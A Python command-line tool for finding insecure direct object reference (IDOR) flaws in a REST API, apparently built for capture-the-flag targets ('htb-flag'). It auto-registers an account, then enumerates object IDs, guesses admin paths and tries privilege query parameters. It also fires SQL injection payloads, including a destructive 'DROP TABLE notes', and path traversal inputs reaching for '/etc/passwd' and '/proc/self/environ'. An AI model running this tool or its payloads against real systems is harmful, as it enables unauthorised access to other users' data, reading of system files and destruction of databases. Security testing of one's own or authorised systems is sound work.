#!/usr/bin/env python3
"""
Core module: Server-Side IDOR Scanner
Automatically probes numeric IDs, admin paths, UUID predictions,
query params, HTTP methods, SQLi, and path traversal.
Integrated into main pipeline after api_endpoint_mapper.
"""
import json
import re
import sys
import time
from pathlib import Path
from typing import Dict, List, Optional

import requests
from rich.console import Console
from rich.table import Table

console = Console()


class ServerIDORScanner:
    """Scans a REST API for Insecure Direct Object Reference vulnerabilities."""

    def __init__(self, base_url: str, token: Optional[str] = None,
                 email: Optional[str] = None, password: Optional[str] = None,
                 timeout: int = 10):
        self.base_url = base_url.rstrip("/")
        if not self.base_url.endswith("/api"):
            self.base_url = f"{self.base_url}/api"
        self.token = token
        self.timeout = timeout
        self.results: Dict[str, List[Dict]] = {
            "numeric_ids": [],
            "admin_paths": [],
            "uuid_predictions": [],
            "query_params": [],
            "http_methods": [],
            "sqli": [],
            "path_traversal": [],
            "custom_ids": [],
        }
        self._ensure_auth(email, password)

    def _ensure_auth(self, email: Optional[str], password: Optional[str]):
        """Auto-register/login if no token provided."""
        if self.token:
            return
        if not email or not password:
            raise ValueError("Provide either token or email+password")
        for endpoint in ["auth/register", "auth/login"]:
            try:
                r = requests.post(
                    f"{self.base_url}/{endpoint}",
                    json={"email": email, "password": password},
                    timeout=self.timeout,
                )
                data = r.json()
                if data.get("success") and data.get("token"):
                    self.token = data["token"]
                    console.print(
                        f"[green]Auth OK via {endpoint}: {email}[/green]"
                    )
                    return
            except Exception as e:
                console.print(f"[red]{endpoint} failed: {e}[/red]")
        raise RuntimeError("Authentication failed")

    def _headers(self) -> Dict[str, str]:
        return {"Authorization": f"Bearer {self.token}"} if self.token else {}

    def _safe_get(self, path: str) -> Optional[requests.Response]:
        try:
            return requests.get(
                f"{self.base_url}{path}",
                headers=self._headers(),
                timeout=self.timeout,
            )
        except Exception:
            return None

    def _safe_post(self, path: str, body: Dict) -> Optional[requests.Response]:
        try:
            return requests.post(
                f"{self.base_url}{path}",
                headers=self._headers(),
                json=body,
                timeout=self.timeout,
            )
        except Exception:
            return None

    def _record(self, category: str, path: str, status: int, body: str):
        entry = {"path": path, "status": status, "body": body[:500]}
        self.results[category].append(entry)
        color = "green" if status == 200 else "yellow" if status == 403 else "red"
        console.print(f"[{color}][{status}][/{color}] {category:20s} {path}")

    # --- Scanners ---

    def scan_numeric_ids(self, endpoint: str = "/notes/{id}",
                         max_id: int = 100) -> List[Dict]:
        console.print("\n[bold cyan][1/7] Numeric ID probe[/bold cyan]")
        for i in range(1, max_id + 1):
            path = endpoint.replace("{id}", str(i))
            r = self._safe_get(path)
            if r and r.status_code == 200:
                self._record("numeric_ids", path, r.status_code, r.text)
        return self.results["numeric_ids"]

    def scan_admin_paths(self, endpoint: str = "/notes/{id}") -> List[Dict]:
        console.print("\n[bold cyan][2/7] Admin path probe[/bold cyan]")
        paths = [
            "admin", "flag", "secret", "root", "test",
            "admin-note-1", "admin-note-2", "the-flag", "htb-flag",
            "superadmin", "system", "config", "backup", "db",
        ]
        for p in paths:
            path = endpoint.replace("{id}", p)
            r = self._safe_get(path)
            if r and r.status_code in (200, 403):
                self._record("admin_paths", path, r.status_code, r.text)
        return self.results["admin_paths"]

    def scan_uuid_predictions(self, endpoint: str = "/notes/{id}") -> List[Dict]:
        console.print("\n[bold cyan][3/7] UUID prediction probe[/bold cyan]")
        uuids = [
            "00000000-0000-0000-0000-000000000001",
            "11111111-1111-1111-1111-111111111111",
            "aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa",
            "admin-note-1", "admin-note-2",
        ]
        for u in uuids:
            path = endpoint.replace("{id}", u)
            r = self._safe_get(path)
            if r and r.status_code == 200:
                self._record("uuid_predictions", path, r.status_code, r.text)
        return self.results["uuid_predictions"]

    def scan_query_params(self, endpoint: str = "/notes") -> List[Dict]:
        console.print("\n[bold cyan][4/7] Query param probe[/bold cyan]")
        params = [
            "?all=true", "?admin=true", "?userId=admin",
            "?include=all", "?role=admin", "?isAdmin=1",
            "?debug=1", "?test=1",
        ]
        for p in params:
            r = self._safe_get(f"{endpoint}{p}")
            if r and r.status_code == 200:
                self._record("query_params", f"{endpoint}{p}", r.status_code, r.text)
        return self.results["query_params"]

    def scan_http_methods(self, endpoint: str = "/notes/1") -> List[Dict]:
        console.print("\n[bold cyan][5/7] HTTP method probe[/bold cyan]")
        methods = ["GET", "POST", "PUT", "PATCH", "DELETE", "OPTIONS", "HEAD"]
        for m in methods:
            try:
                r = requests.request(
                    m, f"{self.base_url}{endpoint}",
                    headers=self._headers(), timeout=self.timeout,
                )
                if r.status_code in (200, 201, 405):
                    self._record("http_methods", f"{m} {endpoint}", r.status_code, r.text)
            except Exception:
                pass
        return self.results["http_methods"]

    def scan_sqli(self, endpoint: str = "/notes/{id}") -> List[Dict]:
        console.print("\n[bold cyan][6/7] SQLi probe[/bold cyan]")
        payloads = [
            "1' OR '1'='1", "1' OR 1=1--", "1; DROP TABLE notes--",
            "admin'--", "1' UNION SELECT * FROM notes--",
            "' OR ''='", "1' AND 1=1--",
        ]
        for p in payloads:
            path = endpoint.replace("{id}", p)
            r = self._safe_get(path)
            if r and r.status_code not in (404, 400):
                self._record("sqli", path, r.status_code, r.text)
        return self.results["sqli"]

    def scan_path_traversal(self, endpoint: str = "/notes/{id}") -> List[Dict]:
        console.print("\n[bold cyan][7/7] Path traversal probe[/bold cyan]")
        payloads = [
            "../flag", "../../flag", "....//flag",
            "%2e%2e/flag", "..%2f..%2fflag",
            "/etc/passwd", "/proc/self/environ",
        ]
        for p in payloads:
            path = endpoint.replace("{id}", p)
            r = self._safe_get(path)
            if r and r.status_code not in (404, 400):
                self._record("path_traversal", path, r.status_code, r.text)
        return self.results["path_traversal"]

    def scan_custom_ids(self, endpoint: str = "/notes/{id}",
                        ids: Optional[List[str]] = None) -> List[Dict]:
        if not ids:
            return []
        console.print(f"\n[bold cyan][EXTRA] Custom ID probe ({len(ids)} ids)[/bold cyan]")
        for i in ids:
            path = endpoint.replace("{id}", i)
            r = self._safe_get(path)
            if r and r.status_code == 200:
                self._record("custom_ids", path, r.status_code, r.text)
        return self.results["custom_ids"]

    def run(self, endpoint: str = "/notes/{id}",
            max_numeric: int = 100,
            custom_ids: Optional[List[str]] = None) -> Dict:
        console.print(f"\n[bold magenta]=== IDOR Scan: {self.base_url} ===[/bold magenta]")
        self.scan_numeric_ids(endpoint, max_numeric)
        self.scan_admin_paths(endpoint)
        self.scan_uuid_predictions(endpoint)
        self.scan_query_params(endpoint.replace("/{id}", ""))
        self.scan_http_methods(endpoint.replace("{id}", "1"))
        self.scan_sqli(endpoint)
        self.scan_path_traversal(endpoint)
        if custom_ids:
            self.scan_custom_ids(endpoint, custom_ids)
        return self.results

    def save_report(self, output_path: str) -> str:
        Path(output_path).parent.mkdir(parents=True, exist_ok=True)
        with open(output_path, "w") as f:
            json.dump(self.results, f, indent=2)
        console.print(f"\n[green]Report saved: {output_path}[/green]")
        return output_path

    def print_summary(self):
        table = Table(title="IDOR Scan Summary")
        table.add_column("Category", style="cyan")
        table.add_column("Hits", justify="right", style="green")
        for cat, hits in self.results.items():
            table.add_row(cat, str(len(hits)))
        console.print(table)


def run_from_cli():
    import argparse
    p = argparse.ArgumentParser(description="Server-side IDOR scanner")
    p.add_argument("--base-url", required=True)
    p.add_argument("--token", default=None)
    p.add_argument("--email", default=None)
    p.add_argument("--password", default=None)
    p.add_argument("--endpoint", default="/notes/{id}")
    p.add_argument("--max-id", type=int, default=100)
    p.add_argument("--custom-ids", nargs="*", default=None)
    p.add_argument("--output", default="reports/idor_scan.json")
    args = p.parse_args()

    scanner = ServerIDORScanner(
        base_url=args.base_url,
        token=args.token,
        email=args.email,
        password=args.password,
    )
    scanner.run(
        endpoint=args.endpoint,
        max_numeric=args.max_id,
        custom_ids=args.custom_ids,
    )
    scanner.print_summary()
    scanner.save_report(args.output)


if __name__ == "__main__":
    run_from_cli()
